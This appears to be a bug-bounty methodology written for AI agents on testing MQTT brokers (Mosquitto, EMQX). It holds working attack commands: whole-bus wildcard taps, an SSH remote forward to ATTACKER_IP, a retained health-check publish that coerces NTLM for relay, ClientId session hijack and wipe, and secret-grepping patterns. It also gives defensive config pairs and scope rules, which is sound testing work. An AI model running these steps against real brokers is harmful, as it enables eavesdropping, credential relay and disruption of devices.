---
technology: "MQTT"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1
source: "enrichment pass 2 (2026-12-03) over the corpus-grounded base; current-year advisories verified against primary sources"
last-refresh: "2026-12-03"
provenance: "corpus-grounded on 2 chains (command-context gate 2026-11-12): chain A — anonymous 1883, nmap mqtt-subscribe retained dump, mqttui topic enum, retained health-check publish -> responder NTLMv2 -> ntlmrelayx; chain B — localhost mosquitto 1.4.15 via ssh -R, mosquitto_sub '$SYS/#', SSH key published in a topic. Upstream: nmap mqtt-subscribe NSE docs (args incl. protocol-level default 4, listen-time 5s, listen-msgs 100), mosquitto.conf(5) + mosquitto_sub(1) (flags -u/-P/-t/-v/-C/-R retained-only; allow_anonymous 1.6.x default true, 2.0 false / true+localhost when no listener), OASIS MQTT 3.1.1 PDF (Table 3.1 CONNACK codes, SUBACK 0x80) and MQTT 5.0 PDF (reason codes 0x86/0x87/0x8A/0x8C, section 4.12 Enhanced authentication). Thin unit, first-class per standing rule. Companion overview: [[mqtt|MQTT]]. Supplement (2026-11-13) rewritten from HackTricks (src/network-services-pentesting/1883-pentesting-mqtt-mosquitto.md), CC BY-NC 4.0, accessed 2026-11-13 — Mosquitto issues #3551/#3553 verified against the eclipse-mosquitto tracker, the $SYS wildcard rule against mosquitto(8), sparkplugFuzzer/mqtt-pwn/python-mqtt-client-shell against their repositories. Enrichment (2026-12-03): expanded to the methodology standard — ranked triage, deepened phase preconditions/decision points/evidence, broker-side config + consumer VULNERABLE/SECURE pairs, scope discipline, a current-year CVE quick table, and a falsifiable coverage closeout. Sources this pass: Eclipse Mosquitto oss-security batch of 2026-11-17 (CVE-2026-110486 WebSocket pre-auth RCE in 2.1.0–2.1.2 -> 2.1.3; CVE-2026-126708 OpenSSL-FIPS short-password auth bypass; CVE-2026-130491/-126763/-129705/-129149/-126706) and the Corgea CVE-2026-110486 write-up; runZero CVE-2026-33356 (Meari IoT Cloud on EMQX, missing per-device subscribe ACL); OSV/GHSA-cp9x-5qwc-fj6r CVE-2026-44725 (EMQX plugin-grant RCE) and SentinelOne CVE-2026-6564 (EMQX Enterprise session-handling bypass); mosquitto_pub(1) --retain semantics; Bishop Fox Sparkplug B fuzzing research and the Eclipse Sparkplug 3.0 spec."
---

# MQTT bug bounty methodology

Target model: an MQTT broker, most commonly Eclipse Mosquitto or EMQX, on TCP/1883 (plaintext) or 8883 (TLS). No protocol-level authentication is guaranteed — every phase starts by asking whether CONNECT with no credentials is accepted. Authorization, if any, lives in broker-side topic ACLs. Treat the broker as shared infrastructure: other clients are real systems, and publishes are state-changing actions — get sign-off before publishing on an engagement target.

## Where the money is (triage priority)

Rank effort by payoff, not by what is easiest to type. On a fresh broker, confirm the anonymous question first (Phase 0–1), then push the top rows:

| Priority | Technique | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | Retained publish into consumed automation | publish rights on a topic a *service* reads | often, on anon brokers | Code-execution-adjacent: NTLM coercion, command/config injection into the consumer — Critical |
| 2 | Anonymous CONNECT + `#` / `$SYS/#` read | 1.x-era default or misconfig | yes | Full bus tap, broker introspection, and any secrets services embed in payloads — High |
| 3 | Cross-tenant subscribe (wildcard broadening) | any authenticated account; missing per-device *subscribe* ACL | low-priv | Another tenant's telemetry/commands (the CVE-2026-33356 class) — High |
| 4 | Retained-message dump | any subscribe right | yes | Last-known config, node inventory, keys — without live traffic — Medium/High |
| 5 | ClientId session hijack / wipe | persistent sessions + a known victim id | varies | Queued-message theft (authed low-priv) or session destruction (unauth) — Medium/High |
| 6 | Pre-auth broker RCE on an unpatched build | vulnerable version (e.g. Mosquitto 2.1.0–2.1.2 WebSocket listener) | yes | Code execution on the broker host — Critical |
| 7 | Credential attacks | CONNECT requires auth | n/a | A config read beats a brute force; dialect feedback (3.1.1 code 4/5 vs 5.0 0x86/0x87) guides it — Medium |
| 8 | Broker admin → host RCE | compromised dashboard/API key | authed high-priv | Erlang/plugin code exec on the broker host (EMQX CVE-2026-44725) — Critical when chained |

Rows 1–4 are the daily bread of MQTT bug bounty; rows 5–8 need either a specific precondition (persistent sessions, an unpatched build) or a prior foothold (admin credential). The surface/gate reference below expands the same ground.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| Anonymous CONNECT + `#` subscribe | broker allows it (1.x-era mosquitto default) | yes | Tap of every message on the bus — High |
| Retained-message dump | any subscribe rights | yes | Last-known state/config/inventory without live traffic — Medium/High |
| `$SYS/#` introspection | $SYS readable (often default) | yes | Broker version, client list, usernames, IPs — Info/Medium |
| Topic-tree enumeration | any subscribe | yes | Internal hostnames/roles (targeting map) — Info |
| Retained publish (state poisoning) | publish rights on a consumed topic | depends | Injection into consuming automation (NTLM coercion, command channels) — High |
| Credential attacks | CONNECT requires auth | n/a | Username/password guessing; 3.1.1 code 4/5 vs 5.0 0x86/0x87 feedback — Medium |

## Noise and scope discipline (what not to do at volume)

The broker is shared infrastructure; other clients are real systems. Subscribe and enumerate freely — those are read-only — but gate every write.

- **A PUBLISH is a state-changing action.** Retained or not, it writes to a bus other clients act on. Publish only with explicit written sign-off, and only the minimum to prove the point. Enumeration never needs a publish.
- **Do not wipe or hijack a persistent session on production.** A CONNECT with Clean Session = 1 on a real device's ClientId destroys its queued commands (the Phase-supplement ClientId attacks). Demonstrate on a session you created yourself, or get sign-off naming the device.
- **Do not brute-force credentials at scale.** mosquitto applies per-listener connection behavior and a 5.0 broker answers reason code `0x8A` "banned" once you trip a lockout — a tripped lockout is a denial of service against legitimate clients. A config read (`password_file`, client connection strings) beats a brute force every time.
- **Time-box live captures.** One subscriber taps the whole bus; you never need parallel subscribers or `-C` loops to "stress" anything. Bound captures with `mosquitto_sub -W <seconds>` (disconnect-after-timeout) or `-C <count>` (disconnect-after-N-messages); the nmap NSE already defaults to a 5-second listen.
- **Exfiltrate only what the proof needs.** Topic trees and `$SYS` records routinely carry third-party data — capture the schema and one redacted sample, not the whole stream. Clean up anything you published.

## Phase 0 — Detect and fingerprint

**Preconditions:** written authorization naming the broker in scope; knowledge of which ports are exposed (1883 plaintext, 8883 TLS, WebSocket on an app-specific port). **Goal:** confirm MQTT, identify the broker and dialect, and capture the baseline responses you will diff against later.

```bash
nmap -p 1883,8883 -sV 198.51.100.10
# 1883/tcp open  mqtt  Mosquitto MQTT v3.1.1 (or: EMQX, RabbitMQ MQTT plugin banner)
nmap -p 1883 --script mqtt-subscribe 198.51.100.10
# | mqtt-subscribe:
# |   Topics and their most recent payloads:
# |     $SYS/brokers/client_status/mqttui-8cec5094: {"status":"online","username":"(null)",
# |       "proto_name":"MQTT","keepalive":60,"proto_ver":4, ...}
```

The mqtt-subscribe NSE (safe/discovery/version) connects, subscribes to its default topics, and reports retained
payloads — for an anonymous broker this is a one-shot estate snapshot before you touch a client. Script arguments:
`mqtt-subscribe.username` / `mqtt-subscribe.password` for authenticated brokers, `mqtt-subscribe.protocol-level`
(default 4 = MQTT 3.1.1; try 5), `mqtt-subscribe.topic` for custom filters, `mqtt-subscribe.listen-time` (default 5s)
and `mqtt-subscribe.listen-msgs` (default 100) to sit on live traffic. A `username: "(null)"` in $SYS client-status
records (as in one observed output) confirms other clients connect anonymously too.

**Identify the implementation — the banner and a companion port tell you which broker you are on**, and the broker decides which CVEs and defaults apply:

| Signal | Broker | Follow-up |
|---|---|---|
| `Mosquitto MQTT v3.1.1` / v5 in `-sV`; `$SYS/broker/version` = `mosquitto X.Y.Z` | Eclipse Mosquitto | `allow_anonymous` default depends on version (1.6.x true, 2.0 false); map the exact version to the CVE table below |
| `EMQX` banner; a dashboard on **18083/tcp** (HTTP) | EMQX | Try the dashboard (historically `admin`/`public`); check the subscribe-ACL class (CVE-2026-33356) and the version-gated RCE/session CVEs |
| `HiveMQ`, `VerneMQ`, `NanoMQ`, or a `RabbitMQ` MQTT-plugin banner | other brokers | Confirm anonymous policy; RabbitMQ's MQTT plugin also exposes Web MQTT (see the WebSocket supplement) |

```bash
# dialect + version straight from the introspection tree (quote $SYS so the shell does not expand it)
mosquitto_sub -h 198.51.100.10 -t '$SYS/broker/version' -C 1
# -> mosquitto version 2.1.1    (or: EMQX 5.9.2, etc.)

# is 8883 actually TLS, or is plaintext the only transport?
openssl s_client -connect 198.51.100.10:8883 -quiet </dev/null 2>&1 | head
```

**Decision point:** if `mqtt-subscribe` or an anonymous `mosquitto_sub` returns any topic, the broker accepts anonymous reads → go to Phase 1. If CONNECT is refused (CONNACK code 5 / reason `0x87`, or a bare TCP close) → go to Phase 2. **Evidence to capture:** the `-sV` banner, the `$SYS/broker/version` string, and the first retained snapshot verbatim — these are your dialect fingerprint and your diff baseline.

## Phase 1 — Anonymous connect and topic enumeration

```bash
# CLI client (Debian/Ubuntu package mosquitto-clients); -v prints topic + payload, -C 1 exits after one message
mosquitto_sub -h 198.51.100.10 -p 1883 -t '#' -v -C 5
# broker introspection tree (wildcard under $SYS):
mosquitto_sub -h 198.51.100.10 -t '$SYS/#' -v
# retained payloads only (no live wait): mosquitto_sub -R is retained-only mode
mosquitto_sub -h 198.51.100.10 -t '#' -v -R -C 20

# interactive TUI (mqttui): topic browser + live publish/subscribe
mqttui -b mqtt://198.51.100.10
```

Read the topic tree as an org chart: one observed topic tree (`<internal-host>/systems/node/secureshare/healthcheck`) named
both an internal application host and a health-check consumer. Record: (1) topic naming scheme, (2) payload formats
(JSON with URLs/IPs/hostnames is the norm), (3) which topics are retained, (4) client ids in `$SYS` status records
(they often embed service names and usernames).

If the port is localhost-bound on a host you have a shell on (observed: mosquitto 1.4.15 on 127.0.0.1:1883), pull it
back with an SSH remote forward and repeat the phases against your own loopback:

```bash
ssh -R 1883:127.0.0.1:1883 ATTACKER_IP -N   # run on the target; then -h 127.0.0.1 locally
```

**Decision point:** does a wildcard subscribe (`#`) return messages? If yes, you have full read — queue every service-consumed topic for Phase 4 and grep every payload for secrets (Phase 3). If `#` is refused per-filter (SUBACK `0x80` in 3.1.1, `0x87` in 5.0) but you hold a low-privilege account, do not stop: try broadening from your own allowed subtree outward (`client/<your-id>/#` → `client/+/#` → `#`) and watch which level the ACL stops you at — the gap between "my subtree" and "the next level up" is the cross-tenant finding (the CVE-2026-33356 shape). **Evidence:** the topic map (names + which are retained), the `$SYS` client/username/IP records, and the exact SUBACK code per denied filter — the codes are your proof of where the ACL boundary sits.

## Phase 2 — Authentication probing (when CONNECT is refused)

The broker's refusal style identifies the dialect and the policy:

- **3.1.1 broker**: CONNACK code 4 (bad user/pass) or 5 (not authorized) — or the connection just closes (spec-allowed). SUBSCRIBE after a valid CONNECT answers SUBACK 0x80 "Failure" per denied filter, with no reason detail.
- **5.0 broker**: CONNACK reason 0x86 (bad username/password), 0x87 (not authorized), 0x8A (banned — you have tripped a lockout), 0x8C (bad authentication method). Denied SUBSCRIBE returns SUBACK 0x87 — use it to map ACL-protected topics.
- **Enhanced auth (5.0)**: an Authentication Method in CONNECT triggers AUTH-packet challenge/response (spec 4.12, e.g. SCRAM); a 0x8C answer means the method name was wrong, not the password.

```bash
mosquitto_sub -h 198.51.100.10 -t '#' -C 1 -u candidate_user -P candidate_pass
# or via NSE: nmap -p 1883 --script mqtt-subscribe --script-args 'mqtt-subscribe.username=...,mqtt-subscribe.password=...'
```

Username/password guessing against MQTT has no first-class observed chain; run it with your standard SSH-style
credential tooling wrapped around a client library, and expect mosquitto's per-listener rate behavior. Credentials
harvested from configs (`/etc/mosquitto/passwd`, `mosquitto.conf` `password_file`, client-side connection strings in
environment variables and source) are the realistic source — a config read beats a brute force.

Before guessing, check two cheaper paths:

- **Default and shipped credentials.** Management planes ship with defaults — EMQX's dashboard historically accepts `admin`/`public` on 18083, and vendor IoT clouds reuse a single service account across devices. A working dashboard login is often a bigger finding than any topic (it reconfigures ACLs and, on EMQX, loads plugins — see CVE-2026-44725).
- **Version-gated auth bypasses.** Match the Phase 0 version against the CVE table: Mosquitto 2.0.0–2.0.22 / 2.1.0–2.1.2 built against OpenSSL 4.0 with the FIPS provider accepts a wrong short password because the hash-comparison return value is unchecked (CVE-2026-126708, fixed 2.0.23 / 2.1.3); EMQX Enterprise ≤ 6.1.0 has a session-handling authentication bypass reachable from a low-privilege session (CVE-2026-6564). These are single-request checks, not brute force — a wrong-but-accepted credential against a FIPS-built 2.0/2.1 broker *is* the proof.

## Phase 3 — Interception (live traffic)

With subscribe rights, `mosquitto_sub -t '#' -v` is a full bus tap: commands to devices, telemetry up, and any
credentials services embed in payloads (one observed broker carried an SSH private key published into the $SYS
hierarchy — always grep retained and live payloads for key material: `-----BEGIN`, tokens, connection strings).

```bash
# bus tap, bounded and logged for evidence; -R pulls the retained set first, then live
mosquitto_sub -h 198.51.100.10 -t '#' -v -W 30 | tee bus-capture.log
# then mine the capture offline, not on the wire
grep -aiE -- '-----BEGIN|password|secret|token|api[_-]?key|Authorization|ssh-rsa|AKIA' bus-capture.log
```

**Evidence:** keep the bounded capture, and for any secret, record the exact topic and whether it was retained (retained = recoverable by any future subscriber with zero live traffic, which raises severity). On a plaintext 1883 broker, note that a passive network position gives the same read without any subscription at all — that is a separate "cleartext on the wire" finding.

## Phase 4 — Retained-message poisoning (the publish-side payoff)

For every topic a *service* consumes (health checks, command channels, config updates):

1. Subscribe and capture the exact payload schema and cadence.
2. Republish with `retain` set and your content — the next consumer read treats it as the publisher's last message.
   `mosquitto_pub`'s retain flag is `-r` / `--retain` (per mosquitto_pub(1): the broker keeps the message as the
   topic's "last known good" value). In mqttui: `mqttui -b mqtt://198.51.100.10 publish -r <topic> '<payload>'`.
   Keep every other JSON field byte-identical except your target field so the consumer's schema check still passes.

   ```bash
   # the exact publish — one request, retained, minimal change (requires explicit sign-off)
   mosquitto_pub -h 198.51.100.10 -t 'host/systems/node/secureshare/healthcheck' -r \
     -m '{"status":"ok","url":"http://ATTACKER_IP/hc"}'
   # cleanup after the PoC: an empty retained payload clears the retained message on a topic
   mosquitto_pub -h 198.51.100.10 -t 'host/systems/node/secureshare/healthcheck' -r -m ''
   ```
3. Observed chain: the `secureshare/healthcheck` topic carried a JSON health-check with a `url` field;
   republishing retained with `url` pointing at the attacker host made the monitoring service fetch it under a
   Windows service account — responder captured NTLMv2 for the service account, then ntlmrelayx relayed the
   same authentication to the internal application. The broker never executed anything; the consumer did.

State-changing: this writes durable state other systems act on. Only with explicit authorization. **Evidence:** capture the original payload, the poisoned payload you sent, and the observed consumer effect (the inbound request to your listener, the captured hash, the changed state) — the proof is the *consumer's* reaction, not the publish itself. Start your listener before you publish (a polling consumer may fetch the retained value the instant it replaces the old one), then restore the retained topic.

## Broker-side code pairs (config and consumer failure modes)

MQTT findings have two code-level roots: the broker's own auth/ACL configuration, and the trust a *consuming* service places in a payload the broker delivered. Both are where remediation lives, so name them in reports.

### mosquitto.conf — anonymous read-everything

```ini
# VULNERABLE — any client connects and subscribes to everything
listener 1883
allow_anonymous true
# no password_file, no acl_file

# SECURE — authenticated, with a per-client ACL file
listener 1883
allow_anonymous false
password_file /etc/mosquitto/passwd
acl_file /etc/mosquitto/aclfile
```

### ACL file — write scoped, read forgotten (the CVE-2026-33356 shape)

The most common real ACL bug is scoping *publish* while leaving *subscribe* wide open — exactly the missing per-device subscribe ACL that let any low-privilege Meari/EMQX account read every tenant's device telemetry (CVE-2026-33356).

```ini
# VULNERABLE aclfile — publishes are scoped, but every client reads every topic
pattern write client/%c/up
topic read #                    # any authenticated client subscribes to the whole bus

# SECURE — read and write both scoped to the client's own subtree (%c = client id, %u = username)
pattern readwrite client/%c/#
```

### Consumer-side — a service that trusts a URL delivered over MQTT

The root of the retained-poisoning payoff: the broker never executes anything; the consumer does.

```python
# VULNERABLE — the consumer fetches an attacker-reachable field from the payload
def on_message(client, userdata, msg):
    data = json.loads(msg.payload)
    requests.get(data["url"])            # retained value -> SSRF / NTLM coercion under the service account

# SECURE — destinations are allowlisted, redirects are not followed, no implicit OS-credential auth
from urllib.parse import urlparse
ALLOWED = {"health.internal.example.com"}

def on_message(client, userdata, msg):
    data = json.loads(msg.payload)
    if urlparse(data["url"]).hostname not in ALLOWED:
        return
    requests.get(data["url"], allow_redirects=False, timeout=5)
```

## Phase 5 — Wrapping up

- TLS broker (8883): same phases, client connects over TLS; plaintext 1883 additionally means passive network
  position = full bus read.
- Report anchors: anonymous CONNECT (config finding), sensitive retained data (data finding), wildcard
  subscription rights (broken access control), retained publish into automation (the High).
- Tools used in this file, in prose: nmap with the mqtt-subscribe NSE, the mosquitto-clients package
  (mosquitto_sub / mosquitto_pub), mqttui, responder and impacket's ntlmrelayx for the coercion chain.

## Supplement (2026-11-13): ClientId session attacks, $SYS matching rules, Sparkplug B, and MQTT-over-WebSocket

Rewritten from HackTricks (src/network-services-pentesting/1883-pentesting-mqtt-mosquitto.md), CC BY-NC 4.0, accessed 2026-11-13; issue references verified against the eclipse-mosquitto GitHub tracker (both issues still open at access date), the wildcard rule against mosquitto(8), and every tool against its repository.

### ClientId collisions: queued-message theft and session wipe (Mosquitto 2.1.2)

Two 2026 Mosquitto issues make the client id — a string the client picks — an attack surface against *persistent sessions* (`clean_session=false` in 3.1.1, or a non-zero Session Expiry in 5.0):

- **Session destruction without authentication** (mosquitto issue #3551): a CONNECT carrying a known ClientId with Clean Session = 1 destroys the stored session for that id — subscriptions and queued QoS 1/2 messages included. Nothing is delivered to you; the value is denial/destruction of a real device's pending state (or erasing evidence).
- **Cross-user queued-message exfiltration** (mosquitto issue #3553, MQTT v5): an authenticated *low-privilege* user connecting with the victim's ClientId attaches to the stored session and receives queued QoS 1/2 messages from topics their ACL does not allow — delivery follows the session keyed by ClientId, not the newly authenticated principal.

Harvest client ids from firmware, mobile/web bundles, device labels, and predictable serial/MAC-derived schemes — offline devices that accumulate queued commands are the juiciest victims. Checks: reconnect with the suspected id and `-d` (in v5, `Session Present = 1` means the broker resumed stored state); watch for messages arriving *before* your own SUBSCRIBE takes effect (inherited queue = hit); on authorized tests, verify the real device returns to an empty session.

```bash
# v5: try to attach to an existing stored session
mosquitto_sub -h 198.51.100.10 -u attacker-user -P 'example-pass' -V 5 \
  -i 'victim-device-clientid' -t 'site/cmd/#' -q 1 --session-expiry-interval 3600 -d
# 3.1.1: destructive variant — connect and disconnect immediately (default clean session wipes state)
mosquitto_sub -h 198.51.100.10 -V mqttv311 -i 'victim-device-clientid' -t '#' -d -C 1
```

### The $SYS matching rule, stated precisely

The wildcard-exclusion rule from the spec and mosquitto(8): **a topic filter beginning with `#` or `+` does not match topic names beginning with `$`** — the $SYS hierarchy does not match a subscription of `#`; to observe it you must subscribe `$SYS/#` explicitly. This is protocol matching behavior, not an ACL bypass: the broker still applies its authorization to the `$SYS/#` subscription. Practical corollary for shell work: single-quote `$SYS` topics (the shell otherwise expands `$SYS` as an environment variable — the mosquitto(8) man page calls this out explicitly).

### Sparkplug B (ICS/OT over MQTT): recon and protocol-aware fuzzing

Sparkplug B layers an OT topic namespace and protobuf-encoded metrics on MQTT, with a strict birth/death lifecycle. Topic shape:

    spBv1.0/{group_id}/{message_type}/{edge_node_id}/{device_id}

Passive recon first: subscribe `spBv1.0/#` (and `STATE/#`) and mine NBIRTH/DBIRTH traffic for live nodes, devices, metric names, aliases, and datatypes; record which message types flow (NBIRTH/DBIRTH/NDATA/DDATA/NCMD/DCMD/NDEATH/DDEATH/STATE) and whether anonymous clients can CONNECT, SUBSCRIBE, or PUBLISH into the namespace. Then protocol-aware tests beat generic fuzzing: lifecycle-order violations (data before birth, death without birth, data after death), metric datatype flips after birth, alias rebinding mid-session, sequence-number replay/gaps/wraparound, and raw protobuf corruption (helper libraries quietly refuse to serialize malformed payloads — mutate the bytes). Bishop Fox's open-source sparkplugFuzzer automates the passive mapping and the fuzz categories; verify that broker ACLs scope per group/role rather than granting blanket `spBv1.0/#`, and that the target rejects/logs malformed topics, protobuf parse failures, and alias rebinding.

### MQTT over WebSocket in web apps

Do not assume 1883/8883 only: browser widgets, dashboards, and chat fronts reach the broker over WebSockets (`ws://`/`wss://`) on app-specific paths such as `/mqtt` or `/ws` (RabbitMQ's Web MQTT plugin conventionally serves `15675/ws`). When testing a site with a realtime widget, mine the frontend: HTML bootstrap objects (`window.__INITIAL_STATE__`, `__NEXT_DATA__`, `drupalSettings`), runtime config files (`env.js`, `config.js`, `settings.json`), and asset/chunk manifests, then grep bundles for `wss://`, `/mqtt`, `/ws`, `mqtt`, `broker`, `clientId`, `username`, `password`, `token` — leaked broker URLs, WebSocket paths, embedded credentials, client ids, and topic naming conventions are routine finds; test the fallback/default credentials bundles define. Per-user channels are often isolated only by topic name (`client/<session-id>/chat_session`) — with a low-privilege account, try broadening the filter (`client/+/chat_session`, then `client/#`; `+` is exactly one level, `#` the remainder) and see if the broker's ACLs stop you. If they do not, one session channel becomes a cross-tenant tap. Quick validation with the Node.js mqtt package over `wss://` (subscribe first with the exact recovered topic, then broaden; `rejectUnauthorized:false` is a TLS-testing convenience, not the vulnerability).

### Small additions

- IoT brokers also run plaintext MQTT on non-standard ports (8001 seen in the wild) — Wireshark spots cleartext CONNECT/SUBSCRIBE/PUBLISH on odd ports where nmap service guesses fail.
- Additional clients worth naming: mqtt-pwn (Akamai's IoT broker assessment framework) and python-mqtt-client-shell (interactive subscribe/publish shell) — both complement mosquitto-clients.
- Phase 4 ordering refinement: start the relay listener *before* poisoning a retained topic (a polling consumer may fetch the retained value the moment it replaces it), and remember an HTTP-to-HTTP relay to another NTLM service is not stopped by SMB signing on the DC.
- External discovery: Shodan `port:1883 MQTT`, plus sweeps of alternative ports with protocol confirmation.

## Verified CVE quick table (weighted to current-year advisories)

Match the Phase 0 broker + version against this table before deep testing; a version inside a pre-auth row is a finding on its own. Techniques above are the product — these are the handful of current advisories that *define* a live check.

| Broker / tool | CVE | Problem | Pre-auth? | Fixed |
|---|---|---|---|---|
| Mosquitto 2.1.0–2.1.2 (built-in WebSocket listener) | CVE-2026-110486 | Empty-frame heap overflow in the WebSocket reader before CONNECT completes → RCE; only with a `protocol websockets` listener on the built-in implementation (`WITH_WEBSOCKETS_BUILTIN=ON`); 2.0.x unaffected | **yes — critical** | 2.1.3 (2.1.4 recommended; 2.1.3 broke legacy SHA-512 hashes) |
| Mosquitto 2.0.0–2.0.22, 2.1.0–2.1.2 | CVE-2026-126708 | Unchecked password-hash return → auth bypass; only when built against OpenSSL 4.0 + FIPS provider, and only for passwords under 8 chars (which then match any other sub-8-char password) | yes — high | 2.0.23 / 2.1.3 |
| Mosquitto 2.1.0–2.1.2 | CVE-2026-129705 | PROXY v2 TLV lets an untrusted proxy inject certificate data → TLS cert-policy bypass on a proxied listener | n/a (trust-boundary) | 2.1.3 |
| Mosquitto 2.0.0–2.0.22, 2.1.0–2.1.2 | CVE-2026-126763 | One client's will-delay value suppresses other clients' delayed wills (cross-client logic bug) | authed | 2.0.23 / 2.1.3 |
| Mosquitto 1.5–1.6.13, 2.0–2.0.22, 2.1.0–2.1.2 | CVE-2026-130491 | Broker-side defect across the branches (GHSA-6hx2-p6j3-qrjg); patch and re-test | — | 2.0.23 / 2.1.3 |
| mosquitto_ctrl 2.1.0–2.1.2 | CVE-2026-129149 / -126706 | **Client-side** crash when the tool connects to a *malicious* broker — matters when you point your own tooling at an attacker-run broker, not when you attack one | n/a | 2.1.3 |
| EMQX (Meari IoT Cloud, 4.x) | CVE-2026-33356 | Missing per-device *subscribe* ACL (CWE-639): any low-priv account subscribes to global wildcards and reads every tenant's telemetry, alert metadata, and camera-artifact links; publish ACLs are enforced, read ACLs are not | authed low-priv | no vendor fix at disclosure |
| EMQX Enterprise ≤ 6.1.0 | CVE-2026-6564 | Session-handling authentication bypass reachable from a low-privilege session (CVSS disputed) | authed low-priv | vendor update |
| EMQX 5.8–6.2.x | CVE-2026-44725 | Stale `emqx ctl plugins allow` grants (no lifetime, no SHA-256 package binding) let a compromised dashboard admin / API key upload and run arbitrary Erlang → RCE on the broker host (GHSA-cp9x-5qwc-fj6r) | authed high-priv | 5.8.11 / 5.9.3 / 5.10.4 / 6.0.3 / 6.1.2 / 6.2.1 |
| Mosquitto 2.1.2 (persistent sessions) | issues #3551 / #3553 | Unauth session destruction, and cross-user queued-message theft, keyed by a known ClientId — mechanics in the ClientId supplement above | yes / authed low-priv | tracker-open at access date |

Older Mosquitto memory-safety CVEs (e.g. CVE-2024-3935) are patch-and-move-on; they do not define a live technique and get at most this one line. Always test the *deployed* version — a `$SYS/broker/version` string of `2.1.1` on the wire is worth more than any package manifest.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*; a claim you attacked hard and could not break is evidence, a checklist you ticked is not. Record the method, the payloads, and the boundary you did not cross for each.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated CONNECT yields a usable subscription | every credential-less CONNECT is refused (CONNACK 5 / reason `0x87` / bare TCP close) and no topic is readable |
| A low-privilege account reads another tenant's topics | wildcard broadening (`+`/`#` outward from your subtree) is denied by SUBACK `0x80`/`0x87` on every out-of-scope filter |
| Retained messages leak state, config, or secrets | an `-R` retained dump returns nothing sensitive, and no key material appears in retained or live payloads |
| A retained publish reaches and steers a consumer | publish into every service-consumed topic is denied, or the consumer validates/allowlists the payload it receives |
| `$SYS` enumerates the actors on the bus | `$SYS/#` is denied, or it carries no usernames, client ids, or client IPs |
| The broker build is exploitable pre-auth | the version is past every fix line in the table above, and any WebSocket listener is patched or removed |
| Sensitive data crosses the wire in cleartext | the broker serves TLS (8883) on every segment you can observe, with no plaintext 1883 fallback carrying the same data |
| Credentials are guessable or harvestable | no credentials sit in reachable configs or client bundles, and the login resists a low-volume guess |

The claim you can rarely close from outside: plaintext-on-the-wire when a client elsewhere publishes over 1883. Name it as a deployment requirement, not a property you proved absent.

## References

Primary sources consulted for this methodology (verification trail):

- OASIS MQTT 3.1.1 (CONNACK Table 3.1, SUBACK 0x80) — https://docs.oasis-open.org/mqtt/mqtt/v3.1.1/mqtt-v3.1.1.html
- OASIS MQTT 5.0 (reason codes 0x86/0x87/0x8A/0x8C, §4.12 Enhanced authentication) — https://docs.oasis-open.org/mqtt/mqtt/v5.0/mqtt-v5.0.html
- nmap `mqtt-subscribe` NSE (args: username/password, protocol-level, topic, listen-time, listen-msgs) — https://nmap.org/nsedoc/scripts/mqtt-subscribe.html
- `mosquitto.conf`(5) — allow_anonymous defaults and ACL directives — https://mosquitto.org/man/mosquitto-conf-5.html
- `mosquitto_sub`(1) / `mosquitto_pub`(1) — flags incl. `-R` retained-only, `-W` timeout, `-r`/`--retain` — https://mosquitto.org/man/mosquitto_pub-1.html
- `mosquitto`(8) — the `#`/`+` do-not-match-`$` rule and the shell-quoting note — https://mosquitto.org/man/mosquitto-8.html
- Eclipse Mosquitto security advisories, oss-security batch 2026-11-17 (CVE-2026-110486, -126708, -130491, -126763, -129705, -129149, -126706) — https://www.openwall.com/lists/oss-security/2026/11/17/14
- Corgea, CVE-2026-110486 WebSocket empty-frame pre-auth RCE write-up — https://corgea.com/research/cve-2026-110486-eclipse-mosquitto-websocket-empty-frame-pre-auth-rce-november-2026
- runZero advisory, Meari/EMQX missing per-device subscribe ACL (CVE-2026-33356) — https://runzero.com/advisories/meari-mqtt-broker-missing-per-device-subscribe-acl-cve-2026-33356
- OSV, EMQX plugin-grant RCE (CVE-2026-44725, GHSA-cp9x-5qwc-fj6r) — https://osv.dev/vulnerability/CVE-2026-44725
- SentinelOne vulnerability database, EMQX Enterprise session-handling bypass (CVE-2026-6564) — https://www.sentinelone.com/vulnerability-database/cve-2026-6564/
- Bishop Fox, Sparkplug B protocol fuzzing (sequence/alias/lifecycle categories) — https://bishopfox.com/blog/sparkplug-b-protocol-fuzzing-with-ai-assistance
- Eclipse Sparkplug specification v3.0.0 — https://www.eclipse.org/tahu/spec/sparkplug_spec.pdf
- Eclipse Mosquitto issue tracker, ClientId session issues #3551 / #3553 — https://github.com/eclipse-mosquitto/mosquitto/issues
- HackTricks, 1883 MQTT/Mosquitto pentesting (CC BY-NC 4.0, accessed 2026-11-13) — supplement source, as credited above
